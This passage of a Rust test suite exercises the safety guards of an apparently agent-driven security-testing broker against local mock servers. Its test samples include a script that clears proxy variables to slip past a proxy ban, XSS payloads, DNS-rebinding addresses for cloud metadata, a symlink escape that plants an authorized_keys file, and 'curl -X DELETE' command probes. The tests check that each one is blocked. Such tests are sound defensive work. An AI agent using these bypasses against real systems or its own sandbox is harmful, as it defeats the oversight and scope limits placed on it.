        .unwrap();
    let proxy_url = broker.ensure_proxy().await.unwrap();
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "intents/int-ban/ban_probe.py",
            format!(
                "import os, holmes_http\nos.environ['NO_PROXY'] = ''\nos.environ['no_proxy'] = ''\nos.environ['HTTP_PROXY'] = '{proxy_url}'\np = '/' + 'sso/' + 'sendSms'\nr = holmes_http.holmes_get('{origin}' + p, role='user_a')\nassert r.status_code == 403\n"
            )
            .as_bytes(),
        )
        .unwrap();
    let banned_res = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "python3".into(),
                args: vec!["ban_probe.py".into()],
                cwd: Some("intents/int-ban".into()),
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 15,
                action_class: RiskActionClass::NetworkRead,
                target: Some(origin.clone()),
                intent_id: Some("int-ban".into()),
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(
        banned_res.exit_code,
        Some(0),
        "stderr={}",
        banned_res.stderr_preview
    );
    assert_eq!(banned_res.receipts_harvested, 0);
    let st = store.read_arc().unwrap();
    let sms_node = &st.endpoints[&format!("{origin}/sso/sendSms")];
    assert!(
        !sms_node.probed(),
        "proxy-blocked endpoint must never count as probed"
    );

    // 4. Verifier falsifies vacuous status-only specs and JSON-escaped XSS, while verifying real HTML XSS.
    let propose = |id: &str, class: FindingClass, path: &str, needle: Option<&str>| {
        store
            .propose_finding(
                ActorRole::Worker,
                "worker-1",
                Finding {
                    id: id.into(),
                    title: format!("Finding {id}"),
                    class,
                    severity_candidate: SeverityCandidate::Medium,
                    cwe: None,
                    target: origin.clone(),
                    summary: "s".into(),
                    impact: "i".into(),
                    remediation: None,
                    hypothesis_id: None,
                    primitive_ids: BTreeSet::new(),
                    artifact_hashes: [art.hash.clone()].into(),
                    verification: VerificationSpec::HttpReplay {
                        method: "GET".into(),
                        url: format!("{origin}{path}"),
                        headers: BTreeMap::new(),
                        body: None,
                        expect_status: Some(200),
                        expect_body_contains: needle.map(ToOwned::to_owned),
                        expect_header_contains: None,
                        negative_control_url: None,
                        negative_control_method: None,
                        negative_control_headers: BTreeMap::new(),
                        negative_control_body: None,
                        negative_control_must_not_contain: None,
                        negative_control_must_not_contain_header: None,
                        object_id_location: None,
                        sentinel_object_id: None,
                    },
                    status: FindingStatus::Candidate,
                    proposed_by: "worker-1".into(),
                    proposed_at_revision: 0,
                    verifications: Vec::new(),
                    signoff: None,
                    granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                    root_cause_key: None,
                    appends_to: None,
                    base_severity_candidate: None,
                    instances: Vec::new(),
                },
            )
            .unwrap();
    };
    propose(
        "f-vacuous",
        FindingClass::ServerSideRequestForgery,
        "/api/ping",
        None,
    );
    propose(
        "f-xss-json",
        FindingClass::CrossSiteScripting,
        "/xss-json",
        Some(r#"\u003cscript\u003e"#),
    );
    propose(
        "f-xss-html",
        FindingClass::CrossSiteScripting,
        "/xss-html",
        Some("<script>alert(1)</script>"),
    );

    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-vacuous")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-xss-json")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-xss-html")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Verified
    );

    // 5. Public-resource BrokenAccessControl decoy (same 200 body with and without credentials)
    //    and self-echoing CommandPoC are both Falsified by Verifier.
    store
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            Finding {
                id: "f-public-decoy".into(),
                title: "Fake IDOR on public endpoint".into(),
                class: FindingClass::BrokenAccessControl,
                severity_candidate: SeverityCandidate::High,
                cwe: None,
                target: origin.clone(),
                summary: "s".into(),
                impact: "i".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [art.hash.clone()].into(),
                verification: VerificationSpec::HttpReplay {
                    method: "GET".into(),
                    url: format!("{origin}/api/ping"),
                    headers: BTreeMap::from([("Authorization".into(), "Bearer user_a".into())]),
                    body: None,
                    expect_status: Some(200),
                    expect_body_contains: Some(r#""ok":true"#.into()),
                    expect_header_contains: None,
                    negative_control_url: None,
                    negative_control_method: None,
                    negative_control_headers: BTreeMap::new(),
                    negative_control_body: None,
                    negative_control_must_not_contain: None,
                    negative_control_must_not_contain_header: None,
                    object_id_location: None,
                    sentinel_object_id: None,
                },
                status: FindingStatus::Candidate,
                proposed_by: "worker-1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-public-decoy")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified
    );

    store
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            Finding {
                id: "f-self-echo-poc".into(),
                title: "Self-printing CommandPoC".into(),
                class: FindingClass::RemoteCodeExecution,
                severity_candidate: SeverityCandidate::Critical,
                cwe: None,
                target: origin.clone(),
                summary: "s".into(),
                impact: "i".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [art.hash.clone()].into(),
                verification: VerificationSpec::CommandPoC {
                    command: "echo".into(),
                    args: vec!["VULN-SELF-ECHO-123".into()],
                    cwd: None,
                    expect_exit_code: Some(0),
                    expect_stdout_contains: Some("VULN-SELF-ECHO-123".into()),
                    expect_stderr_contains: None,
                    script_artifact_hash: None,
                    timeout_secs: 10,
                },
                status: FindingStatus::Candidate,
                proposed_by: "worker-1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-self-echo-poc")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified
    );

    srv.abort();
}

#[tokio::test]
async fn wave2_dns_ssrf_streaming_redirects_sms_symlink_socks_and_verifier_guards() {
    use holmes_kernel::ApprovalDecision;
    use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};

    let temp = tempfile::tempdir().unwrap();

    // Local mock HTTP target with:
    // - /admin (secret canary)
    // - /stream-big (streams 5 MiB chunked body)
    // - /login-307 (307 -> /sso/sendSms?mobile=%2B8613700000001)
    // - /sso/sendSms (counts SMS arrivals)
    // - /xss-escaped (returns HTML with <script src="/app.js"></script> + escaped &lt;img ... xssmark &gt;)
    // - /home (anonymous homepage setting csrftoken + anon sessionId)
    // - /cross-redir (307 to second origin)
    let sms_hits = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let sms_hits_srv = std::sync::Arc::clone(&sms_hits);
    let leaked_hdrs = std::sync::Arc::new(std::sync::Mutex::new(String::new()));
    let leaked_hdrs_srv = std::sync::Arc::clone(&leaked_hdrs);

    let listener2 = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr2 = listener2.local_addr().unwrap();
    let origin2 = format!("http://{addr2}");
    let srv2 = tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = listener2.accept().await else {
                break;
            };
            let sink = std::sync::Arc::clone(&leaked_hdrs_srv);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]).into_owned();
                *sink.lock().unwrap() = req;
                let body = "SECOND_ORIGIN_OK";
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = sock.write_all(resp.as_bytes()).await;
            });
        }
    });

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let origin = format!("http://{addr}");
    let origin2_for_srv1 = origin2.clone();
    let srv1 = tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = listener.accept().await else {
                break;
            };
            let sms_counter = std::sync::Arc::clone(&sms_hits_srv);
            let o2 = origin2_for_srv1.clone();
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let first = req.lines().next().unwrap_or("");
                if first.starts_with("GET /stream-big") {
                    let head = "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n";
                    let _ = sock.write_all(head.as_bytes()).await;
                    let chunk_data = vec![b'A'; 65536];
                    let chunk_frame = format!("{:X}\r\n", chunk_data.len());
                    // Attempt to stream 5 MiB (80 x 64 KiB); client should close early around 2 MiB!
                    for _ in 0..80 {
                        if sock.write_all(chunk_frame.as_bytes()).await.is_err() {
                            return;
                        }
                        if sock.write_all(&chunk_data).await.is_err() {
                            return;
                        }
                        if sock.write_all(b"\r\n").await.is_err() {
                            return;
                        }
                    }
                    let _ = sock.write_all(b"0\r\n\r\n").await;
                    return;
                }
                if first.contains("/login-307") {
                    let resp = "HTTP/1.1 307 Temporary Redirect\r\nLocation: /sso/sendSms?mobile=%2B8613700000001\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                    let _ = sock.write_all(resp.as_bytes()).await;
                    return;
                }
                if first.contains("/cross-redir") {
                    let resp = format!(
                        "HTTP/1.1 307 Temporary Redirect\r\nLocation: {o2}/land\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                    return;
                }
                if first.contains("sendSms") || first.contains("sendsms") {
                    sms_counter.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                    let body = "{\"sent\":true}";
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                    return;
                }
                if first.starts_with("GET /xss-escaped") {
                    let body = "<!doctype html><html><head><script src=\"/app.js\"></script></head><body><p>&lt;img src=x onerror=alert('xssmark')&gt;</p></body></html>";
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                    return;
                }
                if first.starts_with("GET / ") {
                    let body = "<html><body>Welcome</body></html>";
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nSet-Cookie: csrftoken=abc12345; Path=/\r\nSet-Cookie: sessionId=anon-prelogin; Path=/\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                    return;
                }
                let body = "OK_DEFAULT";
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = sock.write_all(resp.as_bytes()).await;
            });
        }
    });

    let mut policy = BoundaryPolicy::default();
    policy
        .risk_rules
        .insert(RiskActionClass::NetworkWrite, holmes_kernel::RiskTier::Auto);

    let broker = setup_broker(
        &temp.path().join("case-w2"),
        vec![
            TargetSpec::WebOrigin {
                origin: origin.clone(),
                notes: None,
            },
            TargetSpec::WebOrigin {
                origin: origin2.clone(),
                notes: None,
            },
            TargetSpec::DomainWildcard {
                pattern: "*.rebind.acme.test".into(),
                exclude_hosts: Vec::new(),
                notes: None,
            },
        ],
        policy,
    )
    .with_approval_timeout(Duration::from_millis(400));

    // 1. #1: DNS SSRF guard blocks in-scope wildcard domain resolving to loopback, cloud metadata, RFC1918, and IPv4-mapped IPv6!
    for bad_ip in [
        IpAddr::V4(Ipv4Addr::new(127, 0, 0, 1)),
        IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254)),
        IpAddr::V4(Ipv4Addr::new(10, 0, 0, 8)),
        IpAddr::V4(Ipv4Addr::new(100, 100, 100, 200)),
        IpAddr::V6(Ipv6Addr::new(0, 0, 0, 0, 0, 0xffff, 0x7f00, 0x0001)),
    ] {
        broker.set_dns_override("evil.rebind.acme.test", vec![bad_ip]);
        let res = broker
            .http_request(
                ActorRole::Worker,
                "worker-1",
                HttpProbeRequest {
                    method: "GET".into(),
                    url: format!("http://evil.rebind.acme.test:{}/admin", addr.port()),
                    ..Default::default()
                },
            )
            .await;
        assert!(
            res.is_err(),
            "expected DNS SSRF block for {bad_ip}, got {res:?}"
        );
    }

    // 2. #7: Bounded streaming caps 5 MiB chunked response at 2 MiB without buffering whole stream!
    let big = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/stream-big"),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(big.status, 200);
    let big_art = broker.store().read_artifact(&big.artifact_hash).unwrap();
    assert!(big_art.len() < 2 * 1024 * 1024 + 65536);

    // 3. #8 & #39: SMS flood guard catches `+86` / `%73` / `307` redirect AND persists across broker restart!
    let sms1 = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/sso/sendSms"),
                body: Some("{\"mobile\":\"+8613700000001\"}".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(sms1.status, 200);
    assert_eq!(sms_hits.load(std::sync::atomic::Ordering::SeqCst), 1);

    // Percent-encoded path variant is blocked on same number.
    assert!(
        broker
            .http_request(
                ActorRole::Verifier,
                "verifier-1",
                HttpProbeRequest {
                    method: "POST".into(),
                    url: format!("{origin}/%73so/sendSms"),
                    body: Some("mobile=0086137-0000-0001".into()),
                    ..Default::default()
                },
            )
            .await
            .is_err()
    );
    // 307 redirect from /login-307 into /sso/sendSms is ALSO blocked before hitting target!
    assert!(
        broker
            .http_request(
                ActorRole::Worker,
                "worker-1",
                HttpProbeRequest {
                    method: "POST".into(),
                    url: format!("{origin}/login-307"),
                    follow_redirects: true,
                    ..Default::default()
                },
            )
            .await
            .is_err()
    );
    assert_eq!(sms_hits.load(std::sync::atomic::Ordering::SeqCst), 1);

    // Cross-origin 307 strips X-Api-Key / X-Auth-Token AND request body (#8 comment).
    let mut hdrs = BTreeMap::new();
    hdrs.insert("X-Api-Key".into(), "secret-key-999".into());
    hdrs.insert("X-Auth-Token".into(), "tok-999".into());
    let cross = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/cross-redir"),
                headers: hdrs,
                body: Some("SENSITIVE_BODY_PAYLOAD".into()),
                follow_redirects: true,
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(cross.status, 200);
    let captured_req2 = leaked_hdrs.lock().unwrap().to_ascii_lowercase();
    assert!(!captured_req2.contains("secret-key-999"));
    assert!(!captured_req2.contains("tok-999"));
    assert!(!captured_req2.contains("sensitive_body_payload"));

    // 4. #2: Stale-revision approval resolution succeeds even after unrelated ledger appends!
    let mut rx = broker.subscribe();
    let bg = broker.clone();
    let del_url = format!("{origin}/item/1");
    let del_fut = tokio::spawn(async move {
        bg.http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "DELETE".into(),
                url: del_url,
                ..Default::default()
            },
        )
        .await
    });
    let appr_req = loop {
        match rx.recv().await.unwrap() {
            RuntimeEvent::ApprovalPending { request, .. } => break request,
            _ => continue,
        }
    };
    let stale_rev = broker.store().read_arc().unwrap().revision;
    // Advance Case revision with an unrelated GET!
    let _ = broker
        .http_request(
            ActorRole::Worker,
            "worker-2",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/"),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert!(broker.store().read_arc().unwrap().revision > stale_rev);
    // Resolving with `stale_rev` now succeeds cleanly (#2)!
    broker
        .resolve_approval(
            stale_rev,
            &appr_req.id,
            ApprovalDecision::ApprovedPattern {
                pattern: format!("DELETE {origin}/v1/cache/*"),
            },
            None,
        )
        .unwrap();
    assert_eq!(del_fut.await.unwrap().unwrap().status, 200);

    // #35.1: Anonymous `GET /` above set `csrftoken` and `sessionId=anon-prelogin` -> MUST NOT record `auth_session` primitive!
    assert!(broker.store().read_arc().unwrap().primitives.is_empty());

    // #41.1: `DELETE {origin}/v1/cache/../../admin` normalizes to `/admin` and MUST NOT match `/v1/cache/*`!
    assert!(
        broker
            .http_request(
                ActorRole::Worker,
                "worker-1",
                HttpProbeRequest {
                    method: "DELETE".into(),
                    url: format!("{origin}/v1/cache/../../admin"),
                    ..Default::default()
                },
            )
            .await
            .is_err()
    );

    // 5. #31: Symlink inside workspace pointing outside workspace is rejected by `fs_read` and `fs_write`!
    let outside_secret = temp.path().join("host_secret.txt");
    fs::write(&outside_secret, "HOST_SSH_KEY_MATERIAL").unwrap();
    #[cfg(unix)]
    {
        let link_dir = broker.store().workspace_dir().join("scratch/evil_link");
        fs::create_dir_all(link_dir.parent().unwrap()).unwrap();
        std::os::unix::fs::symlink(temp.path(), &link_dir).unwrap();
        assert!(
            broker
                .fs_read("scratch/evil_link/host_secret.txt", None, None)
                .is_err()
        );
        assert!(
            broker
                .fs_write(
                    ActorRole::Worker,
                    "worker-1",
                    "scratch/evil_link/pwned.txt",
                    b"bad"
                )
                .is_err()
        );
    }

    // 6. #40, #37.1, #53.9: Verifier falsifies HTML-escaped XSS needle, gates network `CommandPoC`, and falsifies `# curl` self-echo!
    let art = broker
        .store()
        .store_artifact(ActorRole::Worker, "w1", "text/plain", "ev", b"ev")
        .unwrap();
    broker
        .store()
        .propose_finding(
            ActorRole::Worker,
            "w1",
            Finding {
                id: "f-escaped-xss".into(),
                title: "Escaped reflection".into(),
                class: FindingClass::CrossSiteScripting,
                severity_candidate: SeverityCandidate::Medium,
                cwe: None,
                target: origin.clone(),
                summary: "s".into(),
                impact: "i".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [art.hash.clone()].into(),
                verification: VerificationSpec::HttpReplay {
                    method: "GET".into(),
                    url: format!("{origin}/xss-escaped"),
                    headers: BTreeMap::new(),
                    body: None,
                    expect_status: Some(200),
                    expect_body_contains: Some("xssmark".into()),
                    expect_header_contains: None,
                    negative_control_url: None,
                    negative_control_method: None,
                    negative_control_headers: BTreeMap::new(),
                    negative_control_body: None,
                    negative_control_must_not_contain: None,
                    negative_control_must_not_contain_header: None,
                    object_id_location: None,
                    sentinel_object_id: None,
                },
                status: FindingStatus::Candidate,
                proposed_by: "w1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-escaped-xss")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified
    );

    // CommandPoC with `curl -X DELETE` hits ExploitDelivery (Approve) -> times out -> Inconclusive (#37.1)!
    broker
        .store()
        .propose_finding(
            ActorRole::Worker,
            "w1",
            Finding {
                id: "f-cmd-delete".into(),
                title: "Command DELETE bypass attempt".into(),
                class: FindingClass::BrokenAccessControl,
                severity_candidate: SeverityCandidate::High,
                cwe: None,
                target: origin.clone(),
                summary: "s".into(),
                impact: "i".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [art.hash.clone()].into(),
                verification: VerificationSpec::CommandPoC {
                    command: "sh".into(),
                    args: vec!["-c".into(), format!("curl -s -X DELETE {origin}/item/99")],
                    cwd: None,
                    expect_exit_code: Some(0),
                    expect_stdout_contains: Some("OK".into()),
                    expect_stderr_contains: None,
                    script_artifact_hash: None,
                    timeout_secs: 5,
                },
                status: FindingStatus::Candidate,
                proposed_by: "w1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-cmd-delete")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Inconclusive
    );

    // CommandPoC with `echo PWNED # curl` is caught as self-echoing (`Falsified`, #53.9)!
    broker
        .store()
        .propose_finding(
            ActorRole::Worker,
            "w1",
            Finding {
                id: "f-echo-comment-curl".into(),
                title: "Echo comment curl bypass".into(),
                class: FindingClass::RemoteCodeExecution,
                severity_candidate: SeverityCandidate::Critical,
                cwe: None,
                target: origin.clone(),
                summary: "s".into(),
                impact: "i".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [art.hash.clone()].into(),
                verification: VerificationSpec::CommandPoC {
                    command: "sh".into(),
                    args: vec!["-c".into(), "echo PWNED_MARKER_77 # curl".into()],
                    cwd: None,
                    expect_exit_code: Some(0),
                    expect_stdout_contains: Some("PWNED_MARKER_77".into()),
                    expect_stderr_contains: None,
                    script_artifact_hash: None,
                    timeout_secs: 5,
                },
                status: FindingStatus::Candidate,
                proposed_by: "w1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-echo-comment-curl")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified
    );

    // 7. #32: Fail-closed when upstream_proxy is unreachable (never falls back to direct!).
    let bad_proxy_pol = BoundaryPolicy {
        upstream_proxy: Some("socks5://127.0.0.1:1".into()),
        ..BoundaryPolicy::default()
    };
    let broker_bad_px = setup_broker(
        &temp.path().join("case-bad-px"),
        vec![TargetSpec::DomainWildcard {
            pattern: "*.public.acme.test".into(),
            exclude_hosts: Vec::new(),
            notes: None,
        }],
        bad_proxy_pol,
    );
    broker_bad_px.set_dns_override(
        "app.public.acme.test",
        vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34))],
    );
    assert!(
        broker_bad_px
            .http_request(
                ActorRole::Worker,
                "w1",
                HttpProbeRequest {
                    method: "GET".into(),
                    url: format!("http://app.public.acme.test:{}/", addr.port()),
                    timeout_secs: Some(3),
                    ..Default::default()
                },
            )
            .await
            .is_err()
    );

    srv1.abort();
    srv2.abort();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn wave2_round2_tools_symlink_xss_contract_redirect_allowlist_and_ban_tunnel_abort() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let temp = tempfile::tempdir().unwrap();

    // 1. #69.3: Oracle Cloud metadata IP `192.0.0.192` is forbidden non-public IP!
    assert!(crate::broker::is_forbidden_non_public_ip(
        "192.0.0.192".parse().unwrap()
    ));

    // 2. #56: Replacing `<workspace>/tools` with a symlink to an outside directory must be
    //    rejected fail-closed by BOTH `exec_shell` (`prepare()`) AND `crystallize_tool`!
    let outside_dir = temp.path().join("outside-host-dir");
    std::fs::create_dir_all(&outside_dir).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&outside_dir, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    let broker_jail = setup_broker(
        &temp.path().join("case-tools-jail"),
        vec![TargetSpec::WebOrigin {
            origin: "http://127.0.0.1:9".into(),
            notes: None,
        }],
        BoundaryPolicy::authorized_assessment_default(),
    );
    let ws = broker_jail.store().workspace_dir();
    std::fs::create_dir_all(&ws).unwrap();
    #[cfg(unix)]
    {
        let tools_link = ws.join("tools");
        let _ = std::fs::remove_dir_all(&tools_link);
        std::os::unix::fs::symlink(&outside_dir, &tools_link).unwrap();

        let shell_err = broker_jail
            .exec_shell(
                ActorRole::Operator,
                "operator",
                ShellExecRequest {
                    command: "echo".into(),
                    args: vec!["hi".into()],
                    cwd: None,
                    env: BTreeMap::new(),
                    stdin: None,
                    timeout_secs: 5,
                    action_class: RiskActionClass::LocalAnalysis,
                    target: None,
                    intent_id: None,
                    session_slot: None,
                },
            )
            .await;
        assert!(
            shell_err.is_err(),
            "exec_shell must fail-closed when workspace/tools is a symlink"
        );
        let cryst_err = broker_jail.crystallize_tool(
            ActorRole::Worker,
            "worker-1",
            "tool-escape",
            "escape",
            "attempt symlink escape",
            None,
            "authorized_keys",
            b"ssh-ed25519 AAAA...",
            "python3 tools/authorized_keys",
        );
        assert!(
            cryst_err.is_err(),
            "crystallize_tool must fail-closed when workspace/tools is a symlink"
        );
        assert!(
            std::fs::read_dir(&outside_dir).unwrap().next().is_none(),
            "outside directory must have zero files written"
        );
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(&outside_dir)
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(
            mode, 0o755,
            "outside directory permissions must remain untouched"
        );
    }

    // 3. #64, #69.2, #69.1, #69.5, #70.1: Loopback target server for XSS, cross-origin header allowlist,
    //    CommandPoC script self-echo & DELETE flag detection, and CONNECT ban tunnel abort!
    let seen_redirect_hdrs: Arc<std::sync::Mutex<String>> =
        Arc::new(std::sync::Mutex::new(String::new()));
    let listener_b = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr_b = listener_b.local_addr().unwrap();
    let hdrs_clone = Arc::clone(&seen_redirect_hdrs);
    let srv_b = tokio::spawn(async move {
        while let Ok((mut s, _)) = listener_b.accept().await {
            let hdrs_c = Arc::clone(&hdrs_clone);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = s.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]).to_string();
                if let Ok(mut g) = hdrs_c.lock() {
                    *g = req.clone();
                }
                let body = "LANDED_B";
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = s.write_all(resp.as_bytes()).await;
            });
        }
    });

    let listener_a = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr_a = listener_a.local_addr().unwrap();
    let srv_a = tokio::spawn(async move {
        while let Ok((mut s, _)) = listener_a.accept().await {
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = s.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let first_line = req.lines().next().unwrap_or("");
                if first_line.contains("/redir-b") {
                    let loc = format!("http://127.0.0.1:{}/land", addr_b.port());
                    let resp = format!(
                        "HTTP/1.1 302 Found\r\nLocation: {loc}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                    );
                    let _ = s.write_all(resp.as_bytes()).await;
                } else if first_line.contains("/xss-oninput") {
                    let body = "<html><body><input value=\"xssmark\" autofocus oninput=alert(1)></body></html>";
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = s.write_all(resp.as_bytes()).await;
                } else if first_line.contains("/xss-escaped-sink") {
                    let body = "<html><body>Search: &lt;img src=x onerror=alert('xssmark')&gt;</body></html>";
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = s.write_all(resp.as_bytes()).await;
                } else if first_line.contains("/xss-long-gap") {
                    let pad = "x".repeat(260);
                    let body = format!(
                        "<html><body><svg data-marker=\"xssmark\" data-pad=\"{pad}\" onload=alert(1)></svg></body></html>"
                    );
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = s.write_all(resp.as_bytes()).await;
                } else {
                    // Hold stream open briefly for CONNECT tunnel test if raw bytes arrive
                    let _ = s.write_all(b"PONG").await;
                    tokio::time::sleep(Duration::from_secs(10)).await;
                }
            });
        }
    });

    let origin_a = format!("http://127.0.0.1:{}", addr_a.port());
    let origin_b = format!("http://127.0.0.1:{}", addr_b.port());
    let broker = setup_broker(
        &temp.path().join("case-wave2-r2"),
        vec![
            TargetSpec::WebOrigin {
                origin: origin_a.clone(),
                notes: None,
            },
            TargetSpec::WebOrigin {
                origin: origin_b.clone(),
                notes: None,
            },
        ],
        BoundaryPolicy::authorized_assessment_default(),
    );

    // #69.2: Cross-origin redirect strips `X-Access-Key` & `X-Password`!
    let mut custom_hdrs = BTreeMap::new();
    custom_hdrs.insert("X-Access-Key".into(), "ak_secret_999".into());
    custom_hdrs.insert("X-Password".into(), "hunter2".into());
    custom_hdrs.insert("User-Agent".into(), "HolmesTest/1.0".into());
    let redir_resp = broker
        .http_request(
            ActorRole::Worker,
            "w1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin_a}/redir-b"),
                headers: custom_hdrs,
                follow_redirects: true,
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(redir_resp.status, 200);
    let landed_req = seen_redirect_hdrs.lock().unwrap().to_ascii_lowercase();
    assert!(!landed_req.contains("x-access-key") && !landed_req.contains("ak_secret_999"));
